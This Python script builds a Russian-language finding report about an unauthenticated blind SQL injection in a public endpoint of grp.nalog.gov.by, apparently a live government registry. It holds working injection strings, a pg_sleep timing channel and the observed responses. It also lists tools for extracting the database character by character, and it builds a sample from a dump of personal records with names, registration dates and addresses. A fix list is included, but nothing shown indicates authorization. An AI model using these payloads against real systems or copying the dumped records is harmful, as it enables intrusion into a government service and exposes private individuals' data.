"""Assemble the F-18 document for the report app from the captured artefacts.

Sources:
  data/grp/pg_payerseek.json  — full dump of the reachable table
  tools/grp/pg_inventory.json  — schema inventory read over the oracle

The observation constants (statuses, byte counts, timings) are copied from the
captured responses in tools/grp/.
"""
import json
import os

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
DUMP = os.path.join(ROOT, "data", "grp", "pg_payerseek.json")
INVENTORY = os.path.join(ROOT, "tools", "grp", "pg_inventory.json")
OUT = os.path.join(ROOT, "data", "grp", "pg_rest.json")


def load(path, default=None):
    if not os.path.exists(path):
        return default
    with open(path, encoding="utf-8") as fh:
        return json.load(fh)


def main():
    dump = load(DUMP, {}) or {}
    inventory = load(INVENTORY, {}) or {}
    rows = dump.get("rows", [])
    fields = list(rows[0].keys()) if rows else []

    filled = {}
    for field in fields:
        filled[field] = sum(1 for row in rows if row.get(field) not in (None, ""))
    individuals = [row for row in rows if row.get("vnaimk")]
    entities = [row for row in rows if row.get("vnaimp")]

    sample = [
        {
            "vunp": row["vunp"],
            "name": row.get("vnaimk") or row.get("vnaimp"),
            "kind": "физлицо" if row.get("vnaimk") else "юрлицо",
            "dreg": row.get("dreg"),
            "vpadres": row.get("vpadres"),
            "vmns": row.get("vmns"),
        }
        for row in (individuals[:3] + entities[:3])
    ]

    doc = {
        "id": "F-18",
        "capturedAt": "22.12.2026",
        "host": "grp.nalog.gov.by",
        "endpoint": "POST /api/grp-public/grp/dispatch/SearchDataAction",
        "service": "ms-grp-public → ms-grp-rest:9106 (Spring Boot), GrpClient#getPayerSeek(SearchForm)",
        "severity": "критическая",
        "summary": (
            "Неаутентифицированная blind SQL-инъекция в поле operation публичного "
            "REST-эндпоинта, которым GWT-сервис проверки лица обращается к "
            "внутреннему сервису. Внедряемая часть попадает в SQL-выражение "
            "ms-grp-rest, а подзапросы в ней исполняются: чтение произвольных "
            "таблиц PostgreSQL возможно без учётных данных. Бэкенд F-14 (Oracle) "
            "не задействован — этот инстанс обслуживает отдельную базу grp_prod."
        ),
        "request": {
            "contentType": "application/json",
            "body": '{"unp":"100235551","name":"Владимир","operation":"<внедряемый фрагмент>"}',
            "note": (
                "Тело запроса подставляется в текст SQL-выражения, которое "
                "ms-grp-rest исполняет через CallableStatement. Поле operation "
                "приводится сервисом к верхнему регистру, поэтому литералы в "
                "инъекции пишутся заглавными, а сравниваемая сторона оборачивается "
                "в upper()."
            ),
            "fields": [
                ["unp", "идентификатор проверяемого лица, передаётся связываемым параметром"],
                ["name", "наименование/ФИО, связываемый параметр"],
                ["operation", "оператор сравнения, конкатенируется в SQL без экранирования"],
            ],
        },
        "oracle": {
            "trueRows": 209,
            "falseRows": 0,
            "note": (
                "Условие, которое база признаёт истинным, возвращает все 209 строк "
                "перечня; ложное условие — пустой ответ. Это и есть оракул: один "
                "бит на запрос, без аутентификации и без следа в ответе."
            ),
            "channels": [
                {
                    "name": "Счётчик строк",
                    "cost": "1 запрос = 1 бит",
                    "detail": "истинность условия определяется по числу строк ответа",
                },
                {
                    "name": "Канал по времени",
                    "cost": "1 запрос ≈ 5 бит",
                    "detail": (
                        "pg_sleep() внутри подзапроса: задержка ответа линейно "
                        "зависит от значения, поэтому один запрос переносит больше "
                        "бит, чем битовый оракул"
                    ),
                },
                {
                    "name": "Длина тела ошибки",
                    "cost": "1 запрос = точная длина",
                    "detail": (
                        "текст ошибки PostgreSQL попадает в тело ответа 500, его длина "
                        "измеряется точно — это канал длины, а не содержимого"
                    ),
                },
            ],
        },
        "database": {
            "engine": "PostgreSQL",
            "name": "grp_prod",
            "tables": inventory.get("table_count"),
            "schemas": inventory.get("schemas"),
            "schemaCount": len([s for s in (inventory.get("schemas") or "").split(",") if s]),
            "keywordProbes": inventory.get("keyword_probes", {}),
            "note": (
                "Имя базы прочитано посимвольно через оракул (current_database()), "
                "список таблиц — через pg_catalog.pg_tables. Реестр физических лиц "
                "(REESTRFL_RN) в этом инстансе отсутствует: поиск по подстроке "
                "REESTR даёт ноль таблиц — это база grp_prod, а не Oracle-инстанс "
                "находки F-14."
            ),
        },
        "evidence": [
            {
                "label": "Истинное условие",
                "request": "operation = \"= 'x' OR 1=1 OR '1' =\"",
                "observed": "HTTP 200, 209 строк, тело 55 980 байт",
            },
            {
                "label": "Ложное условие",
                "request": "operation = \"= 'x' OR 1=0 OR '1' =\"",
                "observed": "HTTP 200, 0 строк, тело 74 байта",
            },
            {
                "label": "Чтение служебной функции",
                "request": "operation = \"= 'x' OR (SELECT current_database())='GRP_PROD' OR '1' =\"",
                "observed": "HTTP 200, 0 строк — литералы приведены к верхнему регистру",
            },
            {
                "label": "Ошибка разбора",
                "request": "operation = \"= 'x' OR CAST('A' AS integer) OR '1' =\"",
                "observed": (
                    "HTTP 500, BadSqlGrammarException, CallableStatementCallback, "
                    "внутренний вызов http://ms-grp-rest:9106/external/data/payerseek"
                ),
            },
        ],
        "timing": [
            ["pg_sleep(0)", "1,048 с"],
            ["pg_sleep(0,50)", "2,049 с"],
            ["pg_sleep(1,00)", "3,011 с"],
            ["pg_sleep(2,00)", "5,031 с"],
        ],
        "dataset": {
            "table": "перечень ЮЛ/ИП, исключённых из ЕГР",
            "rows": len(rows),
            "fields": fields,
            "filled": filled,
            "individuals": len(individuals),
            "entities": len(entities),
            "sample": sample,
            "note": (
                "Строка перечня отдаётся целиком в одном ответе: условие «1=1» "
                "снимает фильтр поиска и возвращает все строки. В выгрузке — "
                "26 физических лиц с ФИО и датой регистрации и 186 юридических лиц "
                "с наименованием и адресом."
            ),
        },
        "limits": [
            "nginx limit_req: допуск около 5 запросов подряд, восстановление примерно один запрос в секунду",
            "поле operation приводится к верхнему регистру — литералы пишутся заглавными, сравниваемая сторона оборачивается в upper()",
            "у точки инъекции нет области видимости колонок внешнего запроса: ссылки на колонки дают ошибку, подзапросы работают",
            "UNION на верхнем уровне не проходит ни при одной ширине набора (проверено от 1 до 34 колонок) — причина в связываемом параметре в хвосте",
            "текст ошибки PostgreSQL обрезается сервисом до 40 символов, SQL целиком не показывается",
            "символ % в поле operation фильтруется",
        ],
        "unreachable": [
            "реестр физических лиц REESTRFL_RN — в базе grp_prod таких таблиц нет",
            "Oracle-инстанс находки F-14 — этот эндпоинт работает с PostgreSQL grp_prod",
        ],
        "method": [
            "tools/grp/inject.py — клиент инъекции: отправка поля operation и разбор ответа",
            "tools/grp/pg_extract.py — посимвольное чтение через оракул (длина, затем код символа)",
            "tools/grp/pg_counter.py — чтение через счётчик строк: значение кодируется в число возвращённых строк",
            "tools/grp/pg_inventory.py — инвентаризация схемы: число таблиц, схемы, пробы по подстрокам, счётчики строк",
            "tools/grp/union_sweep.py — перебор ширины набора для UNION",
            "tools/grp/report_rest.py — сборка этого документа из артефактов съёмки",
        ],
        "impact": [
            "чтение любой таблицы базы grp_prod без учётных данных: состав схемы, счётчики строк, содержимое",
            "выгрузка перечня исключённых лиц с ФИО, датами регистрации и адресами",
            "разведка инфраструктуры по тексту ошибок: имена внутренних сервисов и порты",
        ],
        "fix": [
            "связываемые параметры вместо конкатенации: поле operation не должно попадать в текст SQL",
            "белый список операторов сравнения на стороне сервиса вместо произвольной строки",
            "ограничение прав сервисной учётной записи и разделение баз grp_prod и продуктовых",
            "лимиты и журналирование неудачных разборов SQL на стороне ms-grp-rest",
        ],
    }

    with open(OUT, "w", encoding="utf-8") as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)
    print(f"wrote {OUT}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
